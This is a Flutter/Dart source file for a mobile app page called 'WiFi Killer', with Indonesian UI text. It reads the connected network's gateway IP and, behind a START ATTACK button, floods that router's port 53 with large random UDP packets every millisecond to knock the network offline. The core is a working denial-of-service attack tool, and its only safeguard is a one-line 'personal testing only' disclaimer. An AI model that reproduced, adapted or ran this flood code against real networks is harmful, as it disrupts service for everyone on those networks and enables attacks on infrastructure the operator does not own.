import 'dart:async';
import 'dart:io';
import 'dart:math';
import 'package:flutter/material.dart';
import 'package:permission_handler/permission_handler.dart';
import 'package:network_info_plus/network_info_plus.dart';
import 'theme/neo.dart';

class WifiKillerPage extends StatefulWidget {
  const WifiKillerPage({super.key});

  @override
  State<WifiKillerPage> createState() => _WifiKillerPageState();
}

class _WifiKillerPageState extends State<WifiKillerPage> {
  String ssid = "-";
  String ip = "-";
  String frequency = "-";
  String routerIp = "-";
  bool isKilling = false;
  Timer? _loopTimer;

  @override
  void initState() {
    super.initState();
    _loadWifiInfo();
  }

  Future<void> _loadWifiInfo() async {
    final info = NetworkInfo();
    final status = await Permission.locationWhenInUse.request();
    if (!status.isGranted) {
      _showAlert("Permission Denied", "Akses lokasi diperlukan untuk membaca info WiFi.");
      return;
    }

    try {
      final name = await info.getWifiName();
      final ipAddr = await info.getWifiIP();
      final gateway = await info.getWifiGatewayIP();
      setState(() {
        ssid = name ?? "-";
        ip = ipAddr ?? "-";
        routerIp = gateway ?? "-";
        frequency = "-";
      });
    } catch (e) {
      setState(() {
        ssid = ip = frequency = routerIp = "Error";
      });
    }
  }

  void _startFlood() {
    if (routerIp == "-" || routerIp == "Error") {
      _showAlert("Error", "Router IP tidak tersedia.");
      return;
    }

    setState(() => isKilling = true);
    _showAlert("Started", "WiFi Killer!\nStop Manually.");

    const targetPort = 53;
    final List<int> payload = List<int>.generate(65495, (_) => Random().nextInt(256));

    _loopTimer = Timer.periodic(const Duration(milliseconds: 1), (_) async {
      try {
        for (int i = 0; i < 2; i++) {
          final socket = await RawDatagramSocket.bind(InternetAddress.anyIPv4, 0);
          for (int j = 0; j < 9; j++) {
            socket.send(payload, InternetAddress(routerIp), targetPort);
          }
          socket.close();
        }
      } catch (_) {}
    });
  }

  void _stopFlood() {
    setState(() => isKilling = false);
    _loopTimer?.cancel();
    _loopTimer = null;
    _showAlert("Stopped", "WiFi flood attack dihentikan.");
  }

  void _showAlert(String title, String message) {
    showDialog(
      context: context,
      builder: (_) => Dialog(
        backgroundColor: Colors.transparent,
        insetPadding: const EdgeInsets.symmetric(horizontal: 28),
        child: NeoCard(
          color: Neo.white,
          borderColor: isKilling ? Neo.cyan : Neo.orange,
          shadowOffset: 8,
          padding: const EdgeInsets.all(24),
          child: Column(mainAxisSize: MainAxisSize.min, children: [
            Container(
              width: 48, height: 48,
              decoration: BoxDecoration(
                shape: BoxShape.circle,
                color: isKilling ? Neo.cyan : Neo.orange,
                border: Border.all(color: Neo.black, width: 3),
              ),
              child: Icon(
                isKilling ? Icons.check_rounded : Icons.info_rounded,
                color: Neo.white, size: 24,
              ),
            ),
            const SizedBox(height: 14),
            Text(title.toUpperCase(), style: const TextStyle(
                color: Neo.black, fontSize: 16, fontWeight: FontWeight.w900, letterSpacing: 1)),
            const SizedBox(height: 8),
            Text(message, textAlign: TextAlign.center,
                style: const TextStyle(color: Neo.textMuted, fontSize: 13, height: 1.5)),
            const SizedBox(height: 20),
            NeoButton(label: 'OK', color: Neo.yellow, onPressed: () => Navigator.pop(context)),
          ]),
        ),
      ),
    );
  }

  Widget _infoRow(String label, String value) {
    return Padding(
      padding: const EdgeInsets.symmetric(vertical: 6),
      child: Row(children: [
        Text("$label: ", style: const TextStyle(
            color: Neo.black, fontWeight: FontWeight.w800, fontSize: 13)),
        Expanded(child: Text(value, style: const TextStyle(
            color: Neo.textMuted, fontSize: 13, fontFamily: 'monospace'))),
      ]),
    );
  }

  @override
  void dispose() {
    _stopFlood();
    super.dispose();
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: Neo.bg,
      appBar: AppBar(
        backgroundColor: Neo.bg,
        surfaceTintColor: Colors.transparent,
        elevation: 0,
        leading: IconButton(
          icon: Container(
            padding: const EdgeInsets.all(6),
            decoration: BoxDecoration(
              color: Neo.white, borderRadius: BorderRadius.circular(10),
              border: Border.all(color: Neo.black, width: 2.5),
              boxShadow: Neo.shadow(offset: 3),
            ),
            child: const Icon(Icons.arrow_back_rounded, color: Neo.black, size: 20),
          ),
          onPressed: () => Navigator.pop(context),
        ),
        title: const Text('WIFI KILLER', style: TextStyle(
            color: Neo.black, fontSize: 16, fontWeight: FontWeight.w900, letterSpacing: 1.2)),
      ),
      body: Padding(
        padding: const EdgeInsets.all(20),
        child: Column(
          crossAxisAlignment: CrossAxisAlignment.start,
          children: [
            const Text('NETWORK ANALYSIS', style: TextStyle(
                color: Neo.black, fontSize: 20, fontWeight: FontWeight.w900, letterSpacing: 1)),
            const SizedBox(height: 8),
            const Text(
              "Feature ini mampu mematikan jaringan WiFi yang anda sambung.\nGunakan hanya untuk testing pribadi.",
              style: TextStyle(color: Neo.textMuted, fontSize: 13, height: 1.5),
            ),
            const SizedBox(height: 20),
            NeoCard(
              borderColor: Neo.cyan,
              padding: const EdgeInsets.all(20),
              child: Column(
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  _infoRow("SSID", ssid),
                  _infoRow("IP Address", ip),
                  _infoRow("Frequency", "$frequency MHz"),
                  _infoRow("Router IP", routerIp),
                ],
              ),
            ),
            const Spacer(),
            NeoButton(
              label: isKilling ? 'STOP ATTACK' : 'START ATTACK',
              icon: isKilling ? Icons.stop_rounded : Icons.wifi_off_rounded,
              color: isKilling ? Neo.cream : Neo.red,
              textColor: isKilling ? Neo.textMuted : Neo.white,
              onPressed: isKilling ? _stopFlood : _startFlood,
            ),
            const SizedBox(height: 16),
            if (isKilling)
              Center(
                child: Column(children: [
                  const CircularProgressIndicator(color: Neo.red, strokeWidth: 3),
                  const SizedBox(height: 10),
                  const Text('Sending Packets...', style: TextStyle(
                      color: Neo.red, fontFamily: 'monospace', fontWeight: FontWeight.w700)),
                ]),
              ),
          ],
        ),
      ),
    );
  }
}
